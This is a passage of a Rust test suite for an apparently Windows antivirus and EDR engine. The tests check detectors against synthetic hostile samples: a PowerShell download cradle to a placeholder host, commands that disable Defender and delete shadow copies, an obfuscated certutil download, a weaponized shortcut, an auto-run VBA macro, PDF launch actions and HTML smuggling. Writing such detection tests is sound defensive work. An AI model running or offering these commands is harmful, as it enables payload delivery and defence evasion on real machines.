    // 2. QuarantineVault stores vault.key DPAPI-sealed on disk.
    let vault_dir = base.join("vault");
    let _vault = QuarantineVault::open(&vault_dir).expect("open vault");
    let raw_key_file = fs::read(vault_dir.join("vault.key")).unwrap();
    assert!(is_dpapi_sealed(&raw_key_file), "vault.key must be DPAPI-sealed");

    // 3. Protected NTFS DACL applies cleanly.
    let sddl = harden_directory_acl(&base).expect("harden NTFS directory ACL");
    assert!(sddl.starts_with("D:P(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)"));

    // 4. DPAPI-sealed binary integrity manifest catches tampering.
    let fake_bin = base.join("rubber_mock.exe");
    let manifest = base.join("integrity.manifest");
    fs::write(&fake_bin, b"original-rubber-binary-bytes").unwrap();

    let s1 = verify_or_seal_binary_integrity(&fake_bin, &manifest).unwrap();
    assert!(matches!(s1, IntegrityStatus::Initialized { .. }));
    let s2 = verify_or_seal_binary_integrity(&fake_bin, &manifest).unwrap();
    assert!(matches!(s2, IntegrityStatus::Verified { .. }));

    fs::write(&fake_bin, b"TAMPERED-rubber-binary-bytes").unwrap();
    let s3 = verify_or_seal_binary_integrity(&fake_bin, &manifest).unwrap();
    assert!(matches!(s3, IntegrityStatus::Tampered { .. }));

    drop(_vault);
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn dashboard_serves_ui_enforces_csrf_and_scans_via_api() {
    use std::io::{Read, Write};
    use std::net::TcpStream;
    use std::sync::Arc;

    let base = std::env::temp_dir().join(format!("rubber_ui_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    let drop_dir = base.join("drop");
    fs::create_dir_all(&drop_dir).unwrap();

    let marker = format!("{}{}", SYNTHETIC_TEST_MARKER_PARTS.0, SYNTHETIC_TEST_MARKER_PARTS.1);
    let sample = drop_dir.join("sample.bin");
    fs::write(&sample, marker.as_bytes()).unwrap();

    let engine = Arc::new(ScanEngine::new());
    let hub = Arc::new(EventHub::new());
    let handle = start_dashboard(
        0, // OS-assigned free localhost port
        engine,
        base.join("vault"),
        base.join("exclusions.redb"),
        base.join("recovery"),
        hub,
    )
    .expect("start localhost dashboard");

    let addr = handle.url().trim_start_matches("http://").to_string();
    let send_http = |raw_req: &str| -> String {
        let mut s = TcpStream::connect(&addr).expect("connect dashboard");
        s.write_all(raw_req.as_bytes()).unwrap();
        let mut resp = String::new();
        let _ = s.read_to_string(&mut resp);
        resp
    };

    // 1. GET / serves dashboard HTML.
    let home = send_http("GET / HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n");
    assert!(home.starts_with("HTTP/1.1 200 OK"));
    assert!(home.contains("RubberAV"));

    // 2. GET /api/status returns valid JSON counters.
    let st = send_http("GET /api/status HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n");
    assert!(st.starts_with("HTTP/1.1 200 OK"));
    assert!(st.contains("\"version\":\"1.4.0\""));

    // 3. POST /api/scan without CSRF token MUST be rejected (403).
    let body = sample.to_string_lossy();
    let no_tok = send_http(&format!(
        "POST /api/scan HTTP/1.1\r\nHost: localhost\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        body.len(),
        body
    ));
    assert!(no_tok.starts_with("HTTP/1.1 403 Forbidden"), "resp: {no_tok}");

    // 4. POST /api/scan WITH valid CSRF token scans file and detects the synthetic threat.
    let with_tok = send_http(&format!(
        "POST /api/scan HTTP/1.1\r\nHost: localhost\r\nX-Rubber-Token: {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        handle.csrf_token(),
        body.len(),
        body
    ));
    assert!(with_tok.starts_with("HTTP/1.1 200 OK"), "resp: {with_tok}");
    assert!(with_tok.contains("\"threats\":1"), "resp: {with_tok}");

    handle.stop();
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn external_rules_ed25519_signing_feed_import_and_cache_invalidation() {
    use std::sync::Arc;

    let base = std::env::temp_dir().join(format!("rubber_rules_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    let keys_dir = base.join("keys");
    let rules_dir = base.join("rules");
    fs::create_dir_all(&rules_dir).unwrap();

    // 1. Generate Ed25519 keypair, write external .rules file, sign & verify.
    let (priv_key, pub_key) = generate_rule_keypair(&keys_dir).expect("keygen");
    let rule_file = rules_dir.join("custom.rules");
    fs::write(
        &rule_file,
        "pattern 80 EXT.CUSTOM_TOKEN CUSTOM-THREAT-TOKEN-99 | External pattern rule\n\
         hex 85 EXT.CUSTOM_HEX DEADBEEF00112233 | External hex rule\n\
         ip 90 EXT.CUSTOM_C2 203.0.113.42 | Custom C2 test IP\n",
    )
    .unwrap();
    let _sig = sign_rules_file(&rule_file, &priv_key).expect("sign rules");
    verify_rules_file(&rule_file, &pub_key).expect("valid Ed25519 signature must pass");

    // Tampering 1 byte MUST cause signature verification and signed load to fail.
    let orig_rules = fs::read(&rule_file).unwrap();
    let mut tampered = orig_rules.clone();
    tampered.push(b'\n');
    fs::write(&rule_file, &tampered).unwrap();
    assert!(verify_rules_file(&rule_file, &pub_key).is_err());
    assert!(load_rules_dir(&rules_dir, Some(&pub_key), 0).is_err());
    fs::write(&rule_file, &orig_rules).unwrap();

    // 2. Import synthetic Abuse.ch-style CSV hash feed into constant-RAM redb store.
    let feed_sample_data = b"unique-external-feed-sample-payload-v1";
    let feed_sha_hex = hex_encode(&sha256_bytes(feed_sample_data));
    let csv_path = base.join("feed.csv");
    fs::write(
        &csv_path,
        format!("# MalwareBazaar style export\n\"{feed_sha_hex}\",\"TestFamily\"\n"),
    )
    .unwrap();
    let feed_db = Arc::new(HashFeedDb::open(&base.join("feed.redb")).unwrap());
    let imported = feed_db.import_feed_file(&csv_path, "abusech").unwrap();
    assert_eq!(imported, 1);

    // 3. Load signed rules + feed into ScanEngine and verify detection & cache invalidation.
    let (_, feed_gen) = feed_db.count_and_generation();
    let pack = load_rules_dir(&rules_dir, Some(&pub_key), feed_gen).expect("signed load");
    assert_eq!(pack.ip_rules.len(), 1);

    let cache = ScanCache::open(&base.join("cache.redb")).unwrap();
    let target_file = base.join("target.bin");
    fs::write(&target_file, b"benign prefix CUSTOM-THREAT-TOKEN-99 suffix").unwrap();

    // Scan FIRST with built-in engine only -> Clean & cached under built-in version.
    let base_engine = ScanEngine::new();
    let v_before = base_engine
        .scan_file_cached(&target_file, &ScanConfig::default(), Some(&cache))
        .unwrap();
    assert_eq!(v_before.severity, Severity::Clean);

    // Scan NEXT with external rule pack -> rules fingerprint differs -> cache auto-invalidates -> Malicious!
    let ext_engine = ScanEngine::with_rules(pack, Some(Arc::clone(&feed_db)));
    let v_after = ext_engine
        .scan_file_cached(&target_file, &ScanConfig::default(), Some(&cache))
        .unwrap();
    assert!(!v_after.from_cache, "new rules fingerprint must invalidate stale cache");
    assert_eq!(v_after.severity, Severity::Malicious);
    assert!(v_after.findings.iter().any(|f| f.rule_id == "EXT.CUSTOM_TOKEN"));

    // Verify external hex pattern & constant-RAM hash feed match.
    let v_hex = ext_engine.scan_bytes(
        Path::new("hex.bin"),
        &[0x00, 0xDE, 0xAD, 0xBE, 0xEF, 0x00, 0x11, 0x22, 0x33, 0xFF],
        &ScanConfig::default(),
    );
    assert!(v_hex.findings.iter().any(|f| f.rule_id == "EXT.CUSTOM_HEX"));

    let v_feed = ext_engine.scan_bytes(Path::new("feed_hit.bin"), feed_sample_data, &ScanConfig::default());
    assert_eq!(v_feed.severity, Severity::Malicious);
    assert!(v_feed.findings.iter().any(|f| f.rule_id == "SIG.EXTERNAL_HASH_FEED"));

    drop(cache);
    drop(feed_db);
    let _ = fs::remove_dir_all(&base);
}

#[cfg(windows)]
#[test]
fn restart_manager_identifies_file_locking_pid_and_service_status_queries() {
    use std::fs::OpenOptions;

    let tmp_file = std::env::temp_dir().join(format!("rubber_rm_lock_{}.txt", std::process::id()));
    fs::write(&tmp_file, b"locked by current test process").unwrap();

    // Hold an open write handle in our own process and confirm RmGetList attributes our PID.
    let open_handle = OpenOptions::new().read(true).write(true).open(&tmp_file).unwrap();
    let lockers = find_locking_pids(std::slice::from_ref(&tmp_file));
    drop(open_handle);
    let _ = fs::remove_file(&tmp_file);

    assert!(
        lockers.iter().any(|(pid, _)| *pid == std::process::id()),
        "Restart Manager should identify current test PID holding lock; got {lockers:?}"
    );

    // Non-admin SCM status check must succeed cleanly.
    let status = query_service_status().expect("query SCM status");
    let _ = status.as_str();
}

#[test]
fn etw_scriptblock_and_scheduled_task_xml_auditor_detect_threats() {
    let base = std::env::temp_dir().join(format!("rubber_tasks_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    fs::create_dir_all(&base).unwrap();

    // 1. UTF-16LE Scheduled Task XML invoking encoded PowerShell cradle.
    let b64 = encode_powershell_b64("IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/a.ps1')");
    let xml = format!(
        "<?xml version=\"1.0\" encoding=\"UTF-16\"?>\n\
         <Task><Actions><Exec>\n\
           <Command>powershell.exe</Command>\n\
           <Arguments>-nop -w hidden -ep bypass -enc {b64}</Arguments>\n\
         </Exec></Actions></Task>"
    );
    let mut utf16 = vec![0xFFu8, 0xFEu8];
    for u in xml.encode_utf16() {
        utf16.extend_from_slice(&u.to_le_bytes());
    }
    fs::write(base.join("SuspiciousUpdater"), &utf16).unwrap();

    // Benign task XML must not fire high-risk alert.
    fs::write(
        base.join("BenignTask"),
        "<Task><Actions><Exec><Command>C:\\Program Files\\App\\sync.exe</Command></Exec></Actions></Task>",
    )
    .unwrap();

    let audit = audit_scheduled_tasks(&base);
    assert_eq!(audit.total_tasks_parsed, 2);
    assert_eq!(audit.alerts.len(), 1);
    assert_eq!(audit.alerts[0].severity, Severity::Malicious);

    // 2. ETW PowerShell Event 4104 ScriptBlock evaluator.
    let alert = evaluate_powershell_scriptblock(
        4242,
        "Set-MpPreference -DisableRealtimeMonitoring $true; vssadmin delete shadows /all /quiet",
    )
    .expect("malicious ScriptBlock must alert");
    assert_eq!(alert.severity, Severity::Malicious);
    assert_eq!(alert.source, "etw_powershell");

    let _ = fs::remove_dir_all(&base);
}

#[test]
fn network_auditor_flags_c2_lolbin_dropzone_and_snapshots_live_tcp() {
    use std::net::Ipv4Addr;

    // 1. Benign browser HTTPS connection produces no alert.
    let benign = TcpConnection {
        pid: 1000,
        exe_name: "msedge.exe".to_string(),
        image_path: Some(r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe".to_string()),
        local_ip: Ipv4Addr::new(192, 168, 1, 10),
        local_port: 54000,
        remote_ip: Ipv4Addr::new(93, 184, 216, 34),
        remote_port: 443,
        state: "ESTABLISHED",
    };
    assert!(evaluate_connection(&benign, &[]).is_none());

    // 2. LOLBin making external connection.
    let lolbin_net = TcpConnection {
        pid: 2000,
        exe_name: "powershell.exe".to_string(),
        image_path: Some(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".to_string()),
        local_ip: Ipv4Addr::new(192, 168, 1, 10),
        local_port: 54001,
        remote_ip: Ipv4Addr::new(93, 184, 216, 34),
        remote_port: 4444,
        state: "ESTABLISHED",
    };
    let a_lol = evaluate_connection(&lolbin_net, &[]).expect("LOLBin external must alert");
    assert_eq!(a_lol.severity, Severity::Malicious);
    assert!(a_lol.findings.iter().any(|f| f.rule_id == "NET.LOLBIN_OUTBOUND"));
    assert!(a_lol.findings.iter().any(|f| f.rule_id == "NET.SUSPICIOUS_PORT"));

    // 3. Drop-zone binary connecting to synthetic test C2 IP + external IP rule.
    let c2_conn = TcpConnection {
        pid: 3000,
        exe_name: "agent.exe".to_string(),
        image_path: Some(r"C:\Users\Test\AppData\Local\Temp\agent.exe".to_string()),
        local_ip: Ipv4Addr::new(192, 168, 1, 10),
        local_port: 54002,
        remote_ip: SYNTHETIC_TEST_C2_IP,
        remote_port: 443,
        state: "ESTABLISHED",
    };
    let ext_rules = vec![ExternalIpRule {
        ip: SYNTHETIC_TEST_C2_IP,
        rule_id: "EXT.C2_LIST".to_string(),
        score: 80,
        detail: "External C2 IP".to_string(),
    }];
    let a_c2 = evaluate_connection(&c2_conn, &ext_rules).expect("C2 IP must alert");
    assert_eq!(a_c2.severity, Severity::Malicious);
    assert!(a_c2.findings.iter().any(|f| f.rule_id == "NET.C2_TEST_IP"));
    assert!(a_c2.findings.iter().any(|f| f.rule_id == "NET.DROPZONE_OUTBOUND"));

    // 4. Live Windows GetExtendedTcpTable snapshot succeeds without Admin.
    #[cfg(windows)]
    {
        let live = snapshot_tcp_connections().expect("GetExtendedTcpTable should succeed");
        assert!(!live.is_empty(), "expected active TCP rows on running Windows host");
    }
}

#[test]
fn document_lnk_pdf_and_html_smuggling_scanners_detect_threats() {
    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();

    // 1. Synthetic weaponized binary .lnk (MS-SHLLINK) invoking powershell with hidden window + padding.
    let mut lnk = vec![0u8; 76];
    lnk[0..4].copy_from_slice(&[0x4C, 0x00, 0x00, 0x00]);
    lnk[4..20].copy_from_slice(&[
        0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x46,
    ]);
    // Flags: HasRelativePath (0x08) | HasArguments (0x20) | IsUnicode (0x80) = 0xA8.
    lnk[20..24].copy_from_slice(&0x0000_00A8u32.to_le_bytes());
    // ShowCommand = SW_SHOWMINNOACTIVE (7).
    lnk[60..64].copy_from_slice(&7u32.to_le_bytes());
    let push_u16_str = |buf: &mut Vec<u8>, s: &str| {
        let u16s: Vec<u16> = s.encode_utf16().collect();
        buf.extend_from_slice(&(u16s.len() as u16).to_le_bytes());
        for w in u16s {
            buf.extend_from_slice(&w.to_le_bytes());
        }
    };
    push_u16_str(&mut lnk, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe");
    let padded = format!("{}-nop -w hidden https://example.invalid/stage.ps1", " ".repeat(90));
    push_u16_str(&mut lnk, &padded);

    let v_lnk = engine.scan_bytes(Path::new("invoice.pdf.lnk"), &lnk, &cfg);
    assert_eq!(v_lnk.file_kind, rubber::FileKind::Lnk);
    assert_eq!(v_lnk.severity, Severity::Malicious);
    assert!(v_lnk.findings.iter().any(|f| f.rule_id == "LNK.WEAPONIZED_SHORTCUT"));

    // 2. Synthetic OOXML .docm with auto-exec VBA macro + external remote template injection.
    let ooxml_bytes = common::build_zip_with_entries(&[
        ("[Content_Types].xml", b"<Types></Types>"),
        (
            "word/vbaProject.bin",
            b"Sub AutoOpen()\r\nCreateObject(\"WScript.Shell\").Run \"powershell\"\r\nEnd Sub",
        ),
        (
            "word/_rels/settings.xml.rels",
            b"<Relationship Type=\"attachedTemplate\" Target=\"https://example.invalid/tpl.dotm\" TargetMode=\"External\"/>",
        ),
    ]);
    let v_doc = engine.scan_bytes(Path::new("report.docm"), &ooxml_bytes, &cfg);
    assert_eq!(v_doc.file_kind, rubber::FileKind::Document);
    assert_eq!(v_doc.severity, Severity::Malicious);
    assert!(v_doc.findings.iter().any(|f| f.rule_id == "DOC.VBA_AUTOEXEC_MACRO"));
    assert!(v_doc.findings.iter().any(|f| f.rule_id == "DOC.REMOTE_TEMPLATE_INJECTION"));

    // 3. Synthetic PDF combining /JavaScript + /OpenAction + /Launch.
    let pdf = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> /Launch (cmd.exe) >> endobj\n%%EOF";
    let v_pdf = engine.scan_bytes(Path::new("statement.pdf"), pdf, &cfg);
    assert_eq!(v_pdf.file_kind, rubber::FileKind::Pdf);
    assert_eq!(v_pdf.severity, Severity::Malicious);
    assert!(v_pdf.findings.iter().any(|f| f.rule_id == "PDF.LAUNCH_ACTION"));
    assert!(v_pdf.findings.iter().any(|f| f.rule_id == "PDF.AUTO_JAVASCRIPT"));

    // 4. Synthetic HTML smuggling dropper.
    let html = b"<html><script>const b=atob('TVqQAAMAAAA=');const blob=new Blob([new Uint8Array(b.length)]);const a=document.createElement('a');a.href=URL.createObjectURL(blob);a.download='doc.iso';a.click();</script></html>";
    let v_html = engine.scan_bytes(Path::new("viewer.html"), html, &cfg);
    assert_eq!(v_html.file_kind, rubber::FileKind::Html);
    assert_eq!(v_html.severity, Severity::Malicious);
    assert!(v_html.findings.iter().any(|f| f.rule_id == "HTML.SMUGGLING_DROPPER"));
}

#[test]
fn ntfs_motw_hidden_ads_and_source_fp_exemption() {
    let base = std::env::temp_dir().join(format!("rubber_ntfs_v12_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    fs::create_dir_all(&base).unwrap();

    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();

    // 1. Rust source code containing defensive keyword strings must NOT trigger script heuristic FPs.
    let rs_file = base.join("detector.rs");
    fs::write(
        &rs_file,
        "const CHECK: &str = \"vssadmin delete shadows; Set-MpPreference -DisableRealtimeMonitoring; certutil -urlcache\";\n",
    )
    .unwrap();
    let v_rs = engine.scan_file(&rs_file, &cfg).unwrap();
    assert_eq!(v_rs.severity, Severity::Clean, "Rust source file must not false-flag: {:?}", v_rs.findings);

    // 2. Mark-of-the-Web parser works deterministically.
    let motw = rubber::parse_zone_identifier("[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://downloads.example/app.ps1\r\n")
        .expect("parse Zone.Identifier");
    assert_eq!(motw.zone_id, 3);
    assert_eq!(motw.host_url.as_deref(), Some("https://downloads.example/app.ps1"));

    // 3. On live NTFS, attach a real :Zone.Identifier + a hidden ADS containing a synthetic PE / marker.
    #[cfg(windows)]
    {
        let carrier = base.join("notes.txt");
        fs::write(&carrier, b"completely benign visible text file").unwrap();
        let marker = format!("{}{}", SYNTHETIC_TEST_MARKER_PARTS.0, SYNTHETIC_TEST_MARKER_PARTS.1);
        let mut hidden_ads = carrier.as_os_str().to_os_string();
        hidden_ads.push(":secret_payload.bin");
        fs::write(&hidden_ads, marker.as_bytes()).unwrap();

        let streams = rubber::enumerate_alternate_streams(&carrier);
        assert!(
            streams.iter().any(|s| s.to_ascii_lowercase().contains("secret_payload.bin")),
            "expected hidden ADS in {streams:?}"
        );

        let v_ads = engine.scan_file(&carrier, &cfg).unwrap();
        assert_eq!(v_ads.severity, Severity::Malicious);
        assert!(v_ads.findings.iter().any(|f| f.rule_id == "NTFS.HIDDEN_ADS_PAYLOAD"));

        // Attach :Zone.Identifier to a suspicious PowerShell script and verify MotW boost.
        let dl_script = base.join("dl.ps1");
        fs::write(&dl_script, b"certutil -urlcache -split -f https://example.invalid/a.bin").unwrap();
        let mut zid = dl_script.as_os_str().to_os_string();
        zid.push(":Zone.Identifier");
        fs::write(&zid, "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://example.invalid/dl.ps1\r\n").unwrap();
        let v_motw = engine.scan_file(&dl_script, &cfg).unwrap();
        assert!(
            v_motw.findings.iter().any(|f| f.rule_id == "TRUST.MOTW_INTERNET_ORIGIN"),
            "expected MotW finding: {:?}",
            v_motw.findings
        );
    }

    let _ = fs::remove_dir_all(&base);
}

#[test]
fn pe_imphash_overlay_and_offline_blocked_cert_rules() {
    // 1. Build synthetic PE with imports and verify deterministic Mandiant imphash + rule match.
    let mut pe = build_injection_pe64();
    let mut tmp_findings = Vec::new();
    let summary = rubber::pe::analyze_pe(Path::new("sample.exe"), &pe, &mut tmp_findings)
        .expect("parse synthetic PE");
    let ih = summary.imphash.expect("imphash should be computed");
    assert_eq!(ih.len(), 32);

    // Load an external imphash rule matching this exact synthetic PE.
    let mut pack = rubber::LoadedRulePack::default();
    rubber::parse_rules_text(
        &format!("imphash {ih} 80 EXT.IMPHASH_FAMILY | Synthetic imphash family match\n"),
        &mut pack,
    )
    .expect("parse imphash rule");
    let eng = ScanEngine::with_rules(pack, None);
    let v_ih = eng.scan_bytes(Path::new("sample.exe"), &pe, &ScanConfig::default());
    assert!(v_ih.findings.iter().any(|f| f.rule_id == "EXT.IMPHASH_FAMILY"));

    // 2. Append an embedded PE inside an overlay and verify PE.EMBEDDED_OVERLAY_PE triggers.
    let inner_pe = build_clean_pe64();
    pe.extend_from_slice(&inner_pe);
    let mut ov_findings = Vec::new();
    let _ = rubber::pe::analyze_pe(Path::new("dropper.exe"), &pe, &mut ov_findings);
    assert!(
        ov_findings.iter().any(|f| f.rule_id == "PE.EMBEDDED_OVERLAY_PE"),
        "expected PE.EMBEDDED_OVERLAY_PE in {ov_findings:?}"
    );

    // 3. Offline blocked_cert rule parses cleanly and blocks a real signed Windows binary's cert thumbprint.
    #[cfg(windows)]
    {
        let notepad = Path::new(r"C:\Windows\System32\notepad.exe");
        if notepad.is_file() {
            let certs = rubber::extract_embedded_cert_sha256s(notepad);
            if let Some(first_cert) = certs.first() {
                let mut block_pack = rubber::LoadedRulePack::default();
                let cert_hex = hex_encode(first_cert);
                rubber::parse_rules_text(
                    &format!("blocked_cert {cert_hex} 85 EXT.REVOKED_CERT | Offline revoked test cert\n"),
                    &mut block_pack,
                )
                .unwrap();
                let block_eng = ScanEngine::with_rules(block_pack, None);
                let v_blk = block_eng.scan_file(notepad, &ScanConfig::default()).unwrap();
                assert_eq!(v_blk.trust, TrustStatus::Tampered);
                assert!(v_blk.findings.iter().any(|f| f.rule_id == "EXT.REVOKED_CERT"));
            }
        }
    }
}

#[test]
fn v12_cmdline_deobf_tree_etw_dga_memscan_and_rule_staging() {
    // 1. Cmdline caret & quote-splicing deobfuscation catches obfuscated certutil & shadow kill.
    let obf_proc = ProcessInfo {
        pid: 8801,
        parent_pid: 4000,
        exe_name: "cmd.exe".to_string(),
        parent_name: Some("explorer.exe".to_string()),
        image_path: None,
        command_line: Some(r#"cmd /c c^e^r^t^u^t^i^l -u"r"l"c"a"c"h"e https://example.invalid/x.exe"#.to_string()),
    };
    let obf_alert = evaluate_process(&obf_proc).expect("obfuscated certutil must alert");
    assert_eq!(obf_alert.severity, Severity::Malicious);
    assert!(obf_alert.findings.iter().any(|f| f.rule_id == "BEH.CMDLINE_OBFUSCATION"));
    assert!(obf_alert.findings.iter().any(|f| f.rule_id == "BEH.LOLBIN_CERTUTIL"));
    assert!(obf_alert.findings.iter().any(|f| f.mitre.as_deref() == Some("T1105")));

    // 2. ProcessTreeScorer accumulates multi-stage low-grade alerts across a lineage into >=70.
    let mut tree = rubber::ProcessTreeScorer::new();
    assert!(tree.record(500, 100, 0).is_none());
    assert!(tree.record(501, 500, 40).is_none());
    let esc = tree.record(502, 501, 35).expect("second stage in lineage should escalate");
    assert_eq!(esc, (100, 75, 2));

    // 3. Expanded driverless ETW event evaluators (WMI 5861, BITS 16403, .NET 151).
    let wmi = rubber::evaluate_etw_event("wmi", 5861, 1234, "CommandLineEventConsumer powershell -enc ...")
        .expect("WMI 5861 must alert");
    assert_eq!(wmi.severity, Severity::Malicious);
    assert!(wmi.findings.iter().any(|f| f.mitre.as_deref() == Some("T1546.003")));

    let bits = rubber::evaluate_etw_event("bits", 16403, 1234, r"https://example.invalid/a.exe -> C:\Users\Public\a.exe")
        .expect("BITS exec transfer must alert");
    assert_eq!(bits.source, "etw_bits");

    let dotnet = rubber::evaluate_etw_event("dotnet", 151, 1234, "Rubeus, Version=1.0.0.0")
        .expect("offensive .NET assembly must alert");
    assert_eq!(dotnet.severity, Severity::Malicious);

    // 4. DNS DGA detector + external domain rule + live non-admin DNS cache query.
    let dga = rubber::evaluate_domain("xqk8vzn3pbm7rft2w.com", &[]).expect("DGA domain must alert");
    assert!(dga.findings.iter().any(|f| f.rule_id == "NET.DGA_DOMAIN"));
    assert!(rubber::evaluate_domain("github.com", &[]).is_none());
    let dom_rules = vec![rubber::ExternalDomainRule {
        domain: "bad-c2.example".to_string(),
        rule_id: "EXT.BAD_DOMAIN".to_string(),
        score: 85,
        detail: "Blocked C2 domain".to_string(),
    }];
    let dom_hit = rubber::evaluate_domain("sub.bad-c2.example", &dom_rules).expect("blocked subdomain must alert");
    assert_eq!(dom_hit.severity, Severity::Malicious);
    let _live_dns = rubber::snapshot_dns_cache();

    // 5. User-mode memory scanner region evaluator detects unbacked PE in RWX private memory.
    let synth_pe = build_clean_pe64();
    let mut mem_findings = Vec::new();
    rubber::evaluate_private_exec_region(
        0x14000000,
        "RWX",
        &synth_pe,
        &ScanEngine::new().signatures,
        &mut mem_findings,
    );
    assert!(mem_findings.iter().any(|f| f.rule_id == "MEM.UNBACKED_PE_INJECTION"));

    // Live self-process memory scan succeeds without Admin.
    let self_report = rubber::scan_process_memory(
        Some(std::process::id()),
        true,
        &ScanEngine::new().signatures,
    )
    .expect("live memscan on self PID should succeed");
    assert_eq!(self_report.processes_scanned, 1);

    // 6. Rule staging smoke-test catches dangerously short patterns (<6 bytes) and passes clean rules.
    let base = std::env::temp_dir().join(format!("rubber_stage_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    fs::create_dir_all(&base).unwrap();
    fs::write(base.join("bad.rules"), "pattern 80 TOO.SHORT abc | Overbroad\n").unwrap();
    let bad_rep = rubber::test_rules_dir(&base, None).expect("staging run");
    assert!(!bad_rep.passed, "short <6 byte pattern must fail staging test");

    fs::write(
        base.join("bad.rules"),
        "pattern 80 GOOD.RULE SPECIFIC-UNIQUE-RULE-TOKEN | Clean specific rule\n",
    )
    .unwrap();
    let good_rep = rubber::test_rules_dir(&base, None).expect("staging run");
    assert!(good_rep.passed, "valid rule pack must pass staging test: {good_rep:?}");

    let _ = fs::remove_dir_all(&base);
}

#[test]
fn v13_working_set_patched_dll_wfp_guardrails_kernel_etw_and_sysmon() {
    use std::net::Ipv4Addr;

    // 1. QueryWorkingSetEx bitfield helper unit check (bit 0 = Valid, bit 15 = Shared).
    let shared_valid = 0x1usize | (1usize << 15);
    let cow_patched = 0x1usize; // Valid == 1, Shared == 0
    let paged_out = 0usize;
    assert_eq!(
        rubber::count_unshared_valid_pages(&[shared_valid, cow_patched, paged_out, cow_patched]),
        2
    );

    // 2. LIVE Windows verification of K32QueryWorkingSetEx copy-on-write patched-DLL detection:
    // Load amsi.dll, trigger harmless identical-byte CoW on 1 byte of its .text, and prove memscan catches it!
    #[cfg(windows)]
    {
        use std::ffi::c_void;
        use windows_sys::Win32::System::Memory::{
            VirtualProtect, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE,
        };
        #[link(name = "kernel32")]
        unsafe extern "system" {
            fn LoadLibraryA(name: *const std::ffi::c_char) -> *mut c_void;
        }
        let h_amsi = unsafe { LoadLibraryA(c"amsi.dll".as_ptr()) };
        if !h_amsi.is_null() {
            let base = h_amsi as usize;
            let hdr = unsafe { std::slice::from_raw_parts(base as *const u8, 0x1000) };
            let pe_off = u32::from_le_bytes(hdr[0x3C..0x40].try_into().unwrap()) as usize;
            let num_sec = u16::from_le_bytes(hdr[pe_off + 6..pe_off + 8].try_into().unwrap()) as usize;
            let opt_sz = u16::from_le_bytes(hdr[pe_off + 20..pe_off + 22].try_into().unwrap()) as usize;
            let sec_off = pe_off + 24 + opt_sz;
            let mut text_va = None;
            for i in 0..num_sec {
                let s = sec_off + i * 40;
                if hdr[s..s + 8].starts_with(b".text\0") {
                    let rva = u32::from_le_bytes(hdr[s + 12..s + 16].try_into().unwrap()) as usize;
                    text_va = Some(base + rva);
                    break;
                }
            }
            if let Some(target_va) = text_va {
                // Trigger genuine copy-on-write by writing the exact same byte back (zero behavioral change).
                let ptr = target_va as *mut u8;
                let mut old_prot = 0u32;
                let ok = unsafe {
                    VirtualProtect(ptr as *const c_void, 1, PAGE_EXECUTE_READWRITE, &mut old_prot)
                };
                if ok != 0 {
                    unsafe {
                        let orig = std::ptr::read_volatile(ptr);
                        std::ptr::write_volatile(ptr, orig);
                        let mut dummy = 0u32;
                        VirtualProtect(ptr as *const c_void, 1, PAGE_EXECUTE_READ, &mut dummy);
                    }
                    let rep = rubber::scan_process_memory(
                        Some(std::process::id()),
                        true,
                        &ScanEngine::new().signatures,
                    )
                    .expect("memscan self after CoW touch");
                    assert!(
                        rep.alerts.iter().any(|a| a.findings.iter().any(|f| {
                            f.rule_id == "MEM.PATCHED_SYSTEM_DLL" && f.detail.contains("amsi.dll")
                        })),
                        "expected MEM.PATCHED_SYSTEM_DLL for amsi.dll in {:?}",
                        rep.alerts
                    );
                }
            }
        }
    }

    // 3. WFP Dynamic Blocker guardrails: reject loopback/broadcast/protected OS/self binaries.
    assert!(rubber::validate_block_ip(Ipv4Addr::new(127, 0, 0, 1)).is_err());
    assert!(rubber::validate_block_ip(Ipv4Addr::new(0, 0, 0, 0)).is_err());
    assert!(rubber::validate_block_ip(Ipv4Addr::new(255, 255, 255, 255)).is_err());
    assert!(rubber::validate_block_ip(Ipv4Addr::new(169, 254, 1, 1)).is_err());
    assert!(rubber::validate_block_ip(SYNTHETIC_TEST_C2_IP).is_ok());

    assert!(rubber::validate_isolate_app(Path::new(r"C:\Windows\System32\lsass.exe")).is_err());
    assert!(rubber::validate_isolate_app(Path::new(r"C:\Windows\System32\svchost.exe")).is_err());
    assert!(rubber::validate_isolate_app(Path::new(r"C:\Tools\rubber.exe")).is_err());
    assert!(rubber::validate_isolate_app(Path::new(r"C:\Users\Test\Downloads\dropper.exe")).is_ok());

    // Open dynamic WFP session: succeeds cleanly when elevated, or returns graceful non-admin error.
    match rubber::WfpBlocker::open_dynamic() {
        Ok(mut blocker) => {
            let id = blocker
                .block_remote_ipv4(SYNTHETIC_TEST_C2_IP, "v13 synthetic dynamic WFP test")
                .expect("dynamic WFP filter add");
            assert_eq!(blocker.active_rules().len(), 1);
            blocker.unblock(id).expect("dynamic WFP filter delete");
            assert!(blocker.active_rules().is_empty());
        }
        Err(msg) => {
            assert!(
                msg.contains("Administrator"),
                "unexpected non-admin WFP error: {msg}"
            );
        }
    }

    // 4. Kernel-Audit-API-Calls LSASS OpenProcess evaluator (non-PPL).
    let lsass_hit = rubber::evaluate_lsass_open_event(4444, 700, 700, 0x0010)
